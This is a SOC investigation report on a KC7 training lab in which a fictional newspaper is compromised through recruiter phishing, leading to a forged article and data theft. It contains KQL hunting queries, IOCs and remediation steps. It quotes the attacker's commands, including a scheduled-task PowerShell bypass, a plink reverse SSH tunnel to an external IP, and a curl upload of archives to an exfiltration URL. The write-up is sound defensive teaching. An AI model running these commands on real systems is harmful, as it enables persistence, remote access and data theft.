# SOC Incident Investigation Report: The Valdorian Times Compromise (A Scandal in Valdoria)

**Author:** Nikhil Nagarajan  
**Incident Type:** Spear-Phishing, Malicious Document Execution, Reverse SSH Tunneling, Data Manipulation, and Exfiltration  
**Affected Organization:** The Valdorian Times (`valdoriantimes[.]news`)  
**Primary Scope:** Editorial Intern Ronnie McLovin (`romclovin` / `A37A-DESKTOP`), Senior Editor Sonia Gose (`sogose` / `UL0M-MACHINE`); Secondary Lure Downloads: Seymour Hersh (`sehersh`), Craig Zimmerman (`crzimmerman`)  
**Platform & Query Language:** KC7 Cyber (Azure Data Explorer / KQL)  
**Status:** Complete

## 1. Executive Summary

The Valdorian Times published an unauthorized front-page article accusing leading political candidate Luffy Monk of corruption and misconduct. Initial editorial review pointed toward an insider threat because the final draft email originated from Editorial Intern Ronnie McLovin's account (`ronnie_mclovin@valdoriantimes[.]news`) and was sent directly to Newspaper Printer Clark Kent.

Log analysis ruled out intentional insider misconduct and established an external intrusion chain. Starting January 5, 2024, an external threat actor ran a multi-wave job-recruiter spear-phishing campaign against Valdorian Times staff using malicious Word documents that dropped a PowerShell payload (`C:\ProgramData\hacktivist_manifesto.ps1`), established scheduled-task persistence, and opened reverse SSH RDP tunnels (`plink.exe`) to external attacker IPs. After compromising Senior Editor Sonia Gose (`UL0M-MACHINE`) and Editorial Intern Ronnie McLovin (`A37A-DESKTOP`), the threat actor used hands-on-keyboard access on `A37A-DESKTOP` on January 31, 2024 to download a fabricated article (`fakestory.docx`), overwrite Ronnie's local print draft (`OpEdFinal_to_print.docx`), and email it to Clark Kent 45 minutes later. The attacker subsequently staged password-protected 7-Zip archives of Ronnie's local files and exfiltrated them via `curl` to `hirejob[.]com`.

## 2. Attack Timeline & MITRE ATT&CK Mapping

| Timestamp (UTC) | Stage | MITRE ATT&CK | Source Table | Event Summary |
| :--- | :--- | :--- | :--- | :--- |
| 2024-01-05 09:42:05 | Initial Access (Wave 1 Delivery) | T1566.002 (Spearphishing Link) | Email | `newspaper_jobs@gmail[.]com` sent fake editorial offer lure (`hxxps://promotionrecruit[.]com/published/Valdorian_Times_Editorial_Offer_Letter.docx`) to Senior Editor Sonia Gose (`CLEAN` verdict). Campaign expanded to 5 additional employees through Jan 13. |
| 2024-01-05 10:23:17 | User Execution (Click) | T1204.001 (Malicious Link) | OutboundNetworkEvents | `UL0M-MACHINE` (`10.10.0[.]3`) sent HTTP GET request to download `Valdorian_Times_Editorial_Offer_Letter.docx`. |
| 2024-01-05 10:24:04 | Payload Delivery | T1204.002 (Malicious File) | FileCreationEvents | `edge.exe` wrote `Valdorian_Times_Editorial_Offer_Letter.docx` to `C:\Users\sogose\Downloads\`. |
| 2024-01-05 10:24:32 | Execution | T1059.001 (PowerShell) | FileCreationEvents / ProcessEvents | `WINWORD.EXE` spawned `C:\ProgramData\hacktivist_manifesto.ps1` on `UL0M-MACHINE`. |
| 2024-01-05 11:22:44 | Persistence | T1053.005 (Scheduled Task) | ProcessEvents | `cmd.exe` created scheduled task `"Hacktivist Manifesto"` running `hacktivist_manifesto.ps1` with `-ExecutionPolicy Bypass` every 5 hours; manual execution followed at `11:55:22`. |
| 2024-01-06 02:39:35 | Command & Control / Discovery | T1572 (Protocol Tunneling); T1033; T1016; T1057; T1135 | ProcessEvents | Attacker launched `plink.exe -R 3389:localhost:3389` over SSH (`$had0w`) to `136.130.190[.]181` on `UL0M-MACHINE`, followed by `whoami`, `ipconfig`, `arp -a`, `tasklist /svc`, and `net view`. |
| 2024-01-10 08:48:16 | Initial Access (Wave 2 Delivery) | T1566.002 (Spearphishing Link) | Email | `valdorias_best_recruiter@gmail[.]com` (18 emails total) sent reporter-hiring lure (`hxxps://promotionrecruit[.]org/share/Editorial_J0b_Openings_2024.docx`) to Editorial Intern Ronnie McLovin (`CLEAN` verdict). |
| 2024-01-10 08:55:07 | User Execution & Infection | T1204.002; T1059.001; T1572; T1033; T1016; T1057; T1135 | OutboundNetworkEvents / FileCreationEvents / ProcessEvents | Ronnie (`10.10.0[.]19` / `A37A-DESKTOP`) clicked the link; `firefox.exe` wrote `Editorial_J0b_Openings_2024.docx` at `08:55:17`; `hacktivist_manifesto.ps1` dropped at `08:55:51`; `plink.exe` tunneled RDP to `168.57.191[.]100` followed by the same 5 discovery commands. |
| 2024-01-31 09:47:51 | Ingress Tool / File Transfer | T1105 (Ingress Tool Transfer) | OutboundNetworkEvents / FileCreationEvents | Hands-on-keyboard session on `A37A-DESKTOP` downloaded `fakestory.docx` from `hxxps://hire-recruit[.]org/files/fakescandal/2024/fakestory.docx` via `edge.exe`. |
| 2024-01-31 10:26:20 | Impact (Data Manipulation) | T1565.001 (Stored Data Manipulation) | ProcessEvents | `cmd.exe` moved `C:\Users\romclovin\Downloads\fakestory.docx` to `C:\Users\romclovin\Documents\OpEdFinal_to_print.docx`, substituting the fabricated story for the approved draft. |
| 2024-01-31 11:11:12 | Impact (Unauthorized Publication) | T1565.001; T1078 (Valid Accounts) | Email | Email sent from `ronnie_mclovin@valdoriantimes[.]news` to `clark_kent@valdoriantimes[.]news` linking `OpEdFinal_to_print.docx` on SharePoint for next-day publication (45 minutes after file swap). |
| 2024-01-31 to 2024-02-10 | Collection & Exfiltration | T1560.001 (Archive via Utility); T1048.002 (Exfiltration Over Asymmetric Encrypted Non-C2 Protocol) | ProcessEvents | Attacker compressed `Memes`, `Desktop`, and `Documents` into three password-protected `.7z` files via `7z.exe` and exfiltrated them via `curl -F` to `hxxps://hirejob[.]com/exfil_processor/upload.php`. |

## 3. Organization Scope & Key Personnel Baseline

Baseline enumeration of `Employees` established an organization size of **100 employees** under domain `valdoriantimes[.]news` (hire dates spanning `2014-01-16` through `2024-01-02`), including **13 editorial staff records**.

```kql
Employees
| summarize count() by company_domain
```

| Employee | Role | Username | Internal IP | Hostname | Relevance to Incident |
| :--- | :--- | :--- | :--- | :--- | :--- |
| Nene Leaks | Editorial Director | `neleaks` | `10.10.0[.]17` | `PPKQ-LAPTOP` | Escalated unauthorized article; confirmed final published copy did not match approved draft. |
| Clark Kent | Newspaper Printer | `clkent` | `10.10.0[.]25` | `6VDG-DESKTOP` | Received final print email from Ronnie's account on Jan 31 and sent article to press. |
| Ronnie McLovin | Editorial Intern | `romclovin` | `10.10.0[.]19` | `A37A-DESKTOP` | Primary compromised endpoint; attacker substituted `OpEdFinal_to_print.docx`, emailed Clark, and exfiltrated `.7z` archives. |
| Sonia Gose | Senior Editor | `sogose` | `10.10.0[.]3` | `UL0M-MACHINE` | Earliest confirmed infection (Jan 5); reported suspicious recruitment email that exposed the broader phishing campaign. |
| Seymour Hersh & Craig Zimmerman | Valdorian Times Staff | `sehersh`, `crzimmerman` | Not exported (lab closed; see Section 7) | Not exported (lab closed; see Section 7) | Secondary blast-radius hosts where `Editorial_J0b_Openings_2024.docx` was written to disk. |

## 4. Technical Investigation & Log Pivots

### 4.1 Verifying the Unauthorized Article Chain

Editorial Director Nene Leaks stated that the published corruption piece on Luffy Monk did not match the candidate article she approved. Newspaper Printer Clark Kent confirmed he printed the file sent by the Editorial Intern (Ronnie McLovin), while Ronnie denied sending it. Querying `Email` verified Clark's account (21 total emails received) and surfaced the exact transmission:

```kql
Email
| where recipient == "clark_kent@valdoriantimes.news" and sender == "ronnie_mclovin@valdoriantimes.news"
```

- **Timestamp:** `2024-01-31 11:11:12 UTC`
- **Sender / Reply-To:** `ronnie_mclovin@valdoriantimes[.]news`
- **Subject:** `URGENT: Final OpEd Draft Edits (Please publish the following article in tomorrow's paper))`
- **Verdict & Link:** `CLEAN` | `hxxps://sharepoint.valdoriantimes[.]news/files/rmclovin/2024/OpEdFinal_to_print.docx`

This confirmed the email genuinely originated from Ronnie's corporate mailbox, requiring endpoint and email-threat analysis to test the insider hypothesis against external account or host compromise.

### 4.2 Campaign Discovery & Patient Zero (Sonia Gose / UL0M-MACHINE)

Senior Editor Sonia Gose reported receiving a suspicious job-related email from `newspaper_jobs@gmail[.]com`. Pivoting on that sender revealed a multi-target phishing wave across six employees between January 5 and January 13, 2024:

```kql
Email
| where sender == "newspaper_jobs@gmail.com"
```

- **Targeted Employees:** `sonia_gose` (Jan 5, `CLEAN` verdict), `linus_torvalds` (Jan 7), `chad_niles` and `tom_brokaw` (Jan 8), and `steve_jobs` and `kenneth_but` (Jan 13). All deliveries after Sonia were flagged `Suspicious`.
- **Infrastructure & Reply-To Pivot:** Lures hosted `Valdorian_Times_Editorial_Offer_Letter.docx` across `promotionrecruit[.]com` and `promotion-recruit[.]com`. Starting with the January 13 batch, the `Reply-To` header pivoted to `valdorias_best_recruiter@gmail[.]com`.

Tracing Sonia's host (`10.10.0[.]3` / `UL0M-MACHINE`) across network, file, and process telemetry confirmed full host compromise:

```kql
OutboundNetworkEvents
| where src_ip == "10.10.0.3" and url == "https://promotionrecruit.com/published/Valdorian_Times_Editorial_Offer_Letter.docx"
```

```kql
FileCreationEvents
| where hostname == "UL0M-MACHINE" and filename contains ".ps1"
```

```kql
ProcessEvents
| where hostname == "UL0M-MACHINE" and process_commandline contains "hacktivist_manifesto.ps1"
```

```kql
ProcessEvents
| where hostname == "UL0M-MACHINE" and process_commandline contains "plink"
```

- **Download & Drop (2024-01-05):** Sonia clicked the lure at `10:23:17 UTC`; `edge.exe` wrote `Valdorian_Times_Editorial_Offer_Letter.docx` at `10:24:04 UTC`; 28 seconds later (`10:24:32 UTC`), `C:\ProgramData\hacktivist_manifesto.ps1` was created and executed with `WINWORD.EXE` as its parent process.
- **Scheduled Task Persistence (11:22:44 UTC):** `cmd.exe` registered an hourly-interval task every 5 hours:

```cmd
schtasks /create /sc hourly /mo 5 /tn "Hacktivist Manifesto" /tr "powershell.exe -ExecutionPolicy Bypass -File C:\ProgramData\hacktivist_manifesto.ps1"
```

- **Reverse SSH Tunnel & Discovery (2024-01-06 02:39:35 UTC):** `cmd.exe` opened an interactive reverse RDP tunnel over SSH to `136.130.190[.]181`, followed by standard situational-awareness commands (`whoami`, `ipconfig`, `arp -a`, `tasklist /svc`, `net view`):

```cmd
plink.exe -R 3389:localhost:3389 -ssh -l $had0w -pw thruthW!llS3tUfree 136.130.190.181
```

### 4.3 Compromising the Editorial Intern (Ronnie McLovin / A37A-DESKTOP) & Blast Radius

Pivoting to the second attacker address (`valdorias_best_recruiter@gmail[.]com`) uncovered **18 phishing emails**, including one delivered to Ronnie McLovin on January 10, 2024 (`CLEAN` verdict):

```kql
Email
| where sender == "valdorias_best_recruiter@gmail.com" and recipient == "ronnie_mclovin@valdoriantimes.news"
```

```kql
OutboundNetworkEvents
| where src_ip == "10.10.0.19" and url == "https://promotionrecruit.org/share/Editorial_J0b_Openings_2024.docx"
```

```kql
FileCreationEvents
| where filename contains "Editorial_J0b_Openings_2024.docx"
```

- **Infection Chain on `A37A-DESKTOP`:** Ronnie received `[EXTERNAL] Breaking News: We're Hiring! Apply Now for Reporter Roles` at `08:48:16 UTC`, clicked the link at `08:55:07 UTC`, and `firefox.exe` wrote `Editorial_J0b_Openings_2024.docx` at `08:55:17 UTC`. At `08:55:51 UTC`, `C:\ProgramData\hacktivist_manifesto.ps1` dropped, followed by the same `plink.exe` reverse SSH tunnel targeting a second C2 IP (`168.57.191[.]100`) and the identical five discovery commands.
- **Blast Radius Finding:** Querying `FileCreationEvents` tenant-wide for `Editorial_J0b_Openings_2024.docx` identified two additional affected users who downloaded the malicious document: **Seymour Hersh (`sehersh`)** and **Craig Zimmerman (`crzimmerman`)**.

### 4.4 Hands-on-Keyboard Article Substitution

With interactive RDP access established on `A37A-DESKTOP`, the attacker staged and swapped the print article on January 31, 2024:

```kql
OutboundNetworkEvents
| where src_ip == "10.10.0.19" and url contains "fakestory.docx"
```

```kql
FileCreationEvents
| where hostname == "A37A-DESKTOP" and filename contains "fakestory"
```

```kql
ProcessEvents
| where hostname == "A37A-DESKTOP" and parent_process_name == "cmd.exe"
| where process_commandline contains "fakestory"
```

- **Fabricated Article Download (09:47:51 UTC):** `edge.exe` downloaded `fakestory.docx` from `hxxps://hire-recruit[.]org/files/fakescandal/2024/fakestory.docx` into `C:\Users\romclovin\Downloads\fakestory.docx`. Notably, Ronnie normally used `firefox.exe` for her Jan 10 download, whereas the attacker used `edge.exe` during the interactive session.
- **Local File Overwrite (10:26:20 UTC):** `cmd.exe` executed the file swap directly:

```cmd
move C:\Users\romclovin\Downloads\fakestory.docx C:\Users\romclovin\Documents\OpEdFinal_to_print.docx
```

- **Publication Trigger (11:11:12 UTC):** Exactly 45 minutes after the file swap, the urgent email linking `OpEdFinal_to_print.docx` was sent from Ronnie's account to Clark Kent, clearing Ronnie of intentional insider collusion.

### 4.5 Data Staging & Exfiltration

Running a timebound `ProcessEvents` audit on `A37A-DESKTOP` from the `fakestory.docx` download through February 10, 2024 exposed follow-on data theft:

```kql
ProcessEvents
| where timestamp between (datetime(2024-01-31 09:47:51) .. datetime(2024-02-10 22:22:22))
| where hostname == "A37A-DESKTOP"
| order by timestamp asc
```

- **Archive Staging (3 `7z.exe` Commands):** The attacker compressed local image and document directories into password-protected archives reusing the SSH tunnel password (`thruthW!llS3tUfree`):

```cmd
7z.exe a -t7z C:\Users\romclovin\Documents\DankMemes.7z C:\Users\romclovin\Memes\*.jpg -p thruthW!llS3tUfree
7z.exe a -t7z C:\Users\romclovin\Documents\MyStolenDataFromDesktop.7z C:\Users\romclovin\Desktop\*.docx -p thruthW!llS3tUfree
7z.exe a -t7z C:\Users\romclovin\Documents\MyStolenDataFromDocuments.7z C:\Users\romclovin\Documents\*.docx -p thruthW!llS3tUfree
```

- **HTTPS Exfiltration & Scope Check:** The attacker uploaded the staged archives via `curl` to `hxxps://hirejob[.]com/exfil_processor/upload.php`:

```cmd
curl -F "file=@C:\Users\romclovin\Documents\*.7z" https://hirejob.com/exfil_processor/upload.php
```

Tenant-wide verification confirmed that exfiltration to `hirejob[.]com` occurred only once and solely from `A37A-DESKTOP`; no other employee host exfiltrated data to this endpoint.

## 5. Indicators of Compromise (IOCs)

| Type | Value (Defanged) | Context |
| :--- | :--- | :--- |
| Email | `newspaper_jobs@gmail[.]com` | Wave 1 spear-phishing sender (6 recipients) |
| Email | `valdorias_best_recruiter@gmail[.]com` | Wave 1 Reply-To pivot and Wave 2 phishing sender (18 recipients) |
| Domain | `promotionrecruit[.]com` | Wave 1 malicious `.docx` hosting domain |
| Domain | `promotion-recruit[.]com` | Wave 1 lookalike hosting domain |
| Domain | `promotionrecruit[.]org` | Wave 2 malicious `.docx` hosting domain (`Editorial_J0b_Openings_2024.docx`) |
| Domain | `hire-recruit[.]org` | Staging domain hosting `fakestory.docx` |
| Domain | `hirejob[.]com` | Exfiltration endpoint domain (`/exfil_processor/upload.php`) |
| IPv4 | `136.130.190[.]181` | Attacker SSH C2 IP used by `plink.exe` on `UL0M-MACHINE` |
| IPv4 | `168.57.191[.]100` | Attacker SSH C2 IP used by `plink.exe` on `A37A-DESKTOP` |
| Attacker Credential | Username: `$had0w` / Password: `thruthW!llS3tUfree` | Hardcoded SSH tunnel credential and `7z.exe` archive encryption password |
| File Hash (SHA256) | `60b854332e393a6a2f0015383969c3ac705126a6b7829b762057a3994967a61f` | `Valdorian_Times_Editorial_Offer_Letter.docx` (Sonia Gose) |
| File Hash (SHA256) | `fa092856280dbddbc08d48ca996ac58eda22f1db978960c9c92ad0bd13ee197e` | `Editorial_J0b_Openings_2024.docx` (Ronnie McLovin, `sehersh`, `crzimmerman`) |
| File Hash (SHA256) | `1c3ef0407d5714037504c52f7abfa86c081fd7a021b52e2abe8a669f92413252` | `C:\ProgramData\hacktivist_manifesto.ps1` (`FileCreationEvents`) |
| File Hash (SHA256) | `5f8a7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f` | `fakestory.docx` (fabricated political article) |
| Persistence Artifact | Scheduled Task: `"Hacktivist Manifesto"` | Runs `powershell.exe -ExecutionPolicy Bypass -File C:\ProgramData\hacktivist_manifesto.ps1` every 5 hours |

## 6. Containment, Eradication & Recovery Recommendations

The response steps below align with [NIST SP 800-61r3](https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-61r3.pdf), [CISA Cybersecurity Performance Goals (CPGs)](https://www.cisa.gov/cybersecurity-performance-goals-cpgs), and [Microsoft incident response guidance for compromised endpoints and accounts](https://learn.microsoft.com/en-us/security/operations/incident-response-playbooks).

### 6.1 Immediate Containment

- **Isolate Compromised Endpoints:** Network-isolate `A37A-DESKTOP` (`10.10.0[.]19`) and `UL0M-MACHINE` (`10.10.0[.]3`) immediately to sever active `plink.exe` reverse SSH sessions, and place `sehersh` and `crzimmerman` workstations under containment pending full triage.
- **Revoke Sessions & Reset Credentials:** Disable and force out-of-band password resets for `romclovin`, `sogose`, `sehersh`, and `crzimmerman`, revoking all active SharePoint, email, and domain sign-in sessions.
- **Block Network & Mail Infrastructure:** Block outbound SSH (`TCP/22`) from user workstations at the perimeter firewall, block `136.130.190[.]181` and `168.57.191[.]100`, sinkhole all five attacker domains (`promotionrecruit[.]com`, `promotion-recruit[.]com`, `promotionrecruit[.]org`, `hire-recruit[.]org`, `hirejob[.]com`), and block both attacker Gmail senders.

### 6.2 Eradication & Persistence Removal

- **Purge Scheduled Tasks & Dropped Payloads:** Remove the `"Hacktivist Manifesto"` scheduled task, delete `C:\ProgramData\hacktivist_manifesto.ps1`, remove unauthorized `plink.exe` binaries and staged `.7z` archives, and verify no secondary persistence mechanisms remain.
- **Re-Image Confirmed Interactive Hosts:** Because the attacker obtained full interactive RDP access on `A37A-DESKTOP` and `UL0M-MACHINE`, re-image both workstations from known-good media after preserving forensic memory and disk images.
- **Purge Phishing Lures Across Mailboxes:** Soft-delete or hard-purge all 6 emails from `newspaper_jobs@gmail[.]com` and all 18 emails from `valdorias_best_recruiter@gmail[.]com` across the tenant so remaining staff cannot click dormant links.

### 6.3 Recovery & Blast-Radius Verification

- **Audit Secondary Download Hosts (`sehersh`, `crzimmerman`):** Inspect `ProcessEvents` and `FileCreationEvents` on both endpoints to determine whether macros executed, `hacktivist_manifesto.ps1` dropped, or `plink.exe` tunnels opened.
- **SharePoint & Editorial Integrity Audit:** Review SharePoint version history for `OpEdFinal_to_print.docx` and other recent drafts, assess what confidential source documents were included in `MyStolenDataFromDesktop.7z` and `MyStolenDataFromDocuments.7z`, and coordinate retraction and legal disclosures with newsroom leadership.

### 6.4 Long-Term Hardening & Editorial Controls

- **Block Office Child Processes & Macros (Attack Surface Reduction):** Block macros in documents downloaded from the Internet (Mark of the Web) and enable Attack Surface Reduction rules preventing `WINWORD.EXE` from spawning PowerShell or `cmd.exe`.
- **Restrict PowerShell & Egress Traffic:** Enforce Constrained Language Mode, PowerShell Script Block Logging, and outbound firewall rules blocking unapproved `TCP/22` (SSH) and unknown upload endpoints from standard workstations.
- **Editorial Two-Person Verification & MFA:** Require phishing-resistant MFA on corporate email and SharePoint, and enforce out-of-band editorial approval before high-impact political stories go to print so a single compromised intern account cannot bypass director sign-off.

## 7. Investigation Limitations & Follow-Up Queries

Before closing the case in a production environment, the following secondary scoping checks should be completed to close remaining telemetry gaps:

- **Secondary Endpoint Triage (`sehersh` & `crzimmerman`):** Confirm whether `hacktivist_manifesto.ps1`, `schtasks`, or `plink.exe` executed on the two other workstations that downloaded `Editorial_J0b_Openings_2024.docx`:

```kql
ProcessEvents
| where username == "sehersh" or username == "crzimmerman"
| where process_commandline contains "hacktivist_manifesto"
   or process_commandline contains "plink"
   or process_commandline contains "schtasks"
```

- **Wave 2 Click Audit:** Only Ronnie's click from the 18 emails sent by `valdorias_best_recruiter@gmail[.]com` was traced end to end. Sweep all outbound traffic against the recruitment lure domains to catch any additional clickers:

```kql
OutboundNetworkEvents
| where url contains "promotionrecruit" or url contains "promotion-recruit"
| distinct src_ip, url
```

- **Granular Post-Exploitation Timestamps:** Exact UTC timestamps for Ronnie's `plink.exe` tunnel, the three `7z.exe` archive commands, and the `curl` upload were observed in chronological order during the Jan 31 to Feb 10 window but not individually exported prior to lab closure. In production, export exact row timestamps and correlate `PassiveDns` across all five attacker domains to identify shared hosting infrastructure.
